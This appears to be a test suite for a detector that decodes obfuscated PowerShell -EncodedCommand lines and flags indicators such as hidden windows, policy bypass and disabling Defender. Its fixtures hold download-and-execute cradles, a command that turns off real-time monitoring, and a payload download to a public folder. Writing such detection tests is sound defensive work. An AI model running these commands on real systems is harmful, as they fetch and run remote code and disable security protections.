import base64

def _enc(script):
    return base64.b64encode(script.encode("utf-16-le")).decode()

def t1():
    script = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.40/a.ps1')"
    cmd = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + _enc(script)
    got = decode_encoded_command(cmd)
    assert got == script, (
        "-EncodedCommand takes base64 of the script as UTF-16LE (two bytes per character), so decode the base64 "
        f"and then .decode('utf-16-le'). Expected {script!r}, got {got!r}")
__t("Decodes a plain -EncodedCommand", t1)

def t2():
    script = "Get-Process | Out-File C:\\Users\\Public\\p.txt"
    for sw in ["-e", "-E", "-en", "-ENC", "-enco", "-encodedc", "-ec", "/enc", "--enc", "\u2013enc", "-EncodedCommand"]:
        cmd = f"powershell {sw} {_enc(script)}"
        got = decode_encoded_command(cmd)
        assert got == script, (
            f"PowerShell accepts {sw!r} as -EncodedCommand (any start from -e, plus -ec, with -, --, / or an en dash); "
            f"got {got!r}")
    assert decode_encoded_command("powershell -ExecutionPolicy Bypass -File x.ps1") is None, (
        "-ExecutionPolicy starts with e but 'ex' is not a start of 'encodedcommand', so there is nothing to decode")
__t("Every accepted spelling of the switch", t2)

def t3():
    script = "whoami /all"
    b = _enc(script).rstrip("=")
    for cmd in [f'cmd /c "powershell -nop -enc {b}"', f"powershell -enc '{_enc(script)}'"]:
        got = decode_encoded_command(cmd)
        assert got == script, f"quotes around the argument and missing '=' padding must be handled; {cmd!r} gave {got!r}"
    assert decode_encoded_command("powershell -enc not*base64!") is None, "an argument that is not base64 gives None"
    odd = base64.b64encode(b"abc").decode()
    assert decode_encoded_command("powershell -enc " + odd) is None, (
        "UTF-16LE needs an even number of bytes; 3 bytes cannot be a real encoded command, so return None")
__t("Quotes, missing padding and junk", t3)

def t4():
    inner = "Set-MpPreference -DisableRealtimeMonitoring $true; iex (iwr http://198.51.100.12/s -UseBasicParsing)"
    middle = "powershell -w hidden -ep bypass -ec " + _enc(inner)
    outer = "powershell -nop -e " + _enc(middle)
    layers = decode_layers(outer)
    assert layers == [middle, inner], (
        f"the first layer is itself an encoded PowerShell command; peel both. Expected 2 layers, got {layers}")
    got = indicators(outer)
    assert got == ["bypass", "defender-off", "download", "hidden", "iex"], (
        "indicators come from the outer line AND every decoded layer: -w hidden, -ep bypass, Set-MpPreference "
        f"-Disable... $true, iwr and iex. Got {got}")
__t("Nested layers and indicators", t4)

def t5():
    stage = "$c=New-Object Net.WebClient;$c.DownloadFile('http://192.0.2.15/p.exe','C:\\Users\\Public\\p.exe')"
    blob16 = base64.b64encode(stage.encode("utf-16-le")).decode()
    s1 = f"$s=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{blob16}'));iex $s"
    blob8 = base64.b64encode(stage.encode("utf-8")).decode()
    s2 = f"iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\"{blob8}\")))"
    for s in (s1, s2):
        layers = decode_layers("powershell -enc " + _enc(s))
        assert layers == [s, stage], (
            "inside a layer, [Convert]::FromBase64String('...') hides the next stage: decode it as UTF-16LE when the "
            f"layer uses [Text.Encoding]::Unicode, else UTF-8. Expected [layer, stage], got {layers}")
    assert indicators("powershell -enc " + _enc(s1)) == ["download", "iex"]
    deep = "Write-Output done"
    for _ in range(8):
        deep = "powershell -enc " + _enc(deep)
    assert len(decode_layers(deep)) == 5 and len(decode_layers(deep, max_depth=10)) == 8, (
        "stop after max_depth layers (default 5) so a hostile sample cannot keep you busy forever")
__t("FromBase64String stages and the depth limit", t5, True)

def t6():
    benign = "powershell -NoProfile -Command Get-ChildItem C:\\Reports -Filter *.csv"
    assert decode_encoded_command(benign) is None and decode_layers(benign) == [] and indicators(benign) == [], (
        "a normal admin command has nothing to decode and no indicators")
    lines = [f"powershell -enc {_enc('Write-Output ' + str(i))}" for i in range(2000)]
    got = [decode_encoded_command(l) for l in lines]
    assert got == ["Write-Output " + str(i) for i in range(2000)], "decode 2,000 command lines from a process log"
__t("Benign commands and 2,000 lines", t6, True)
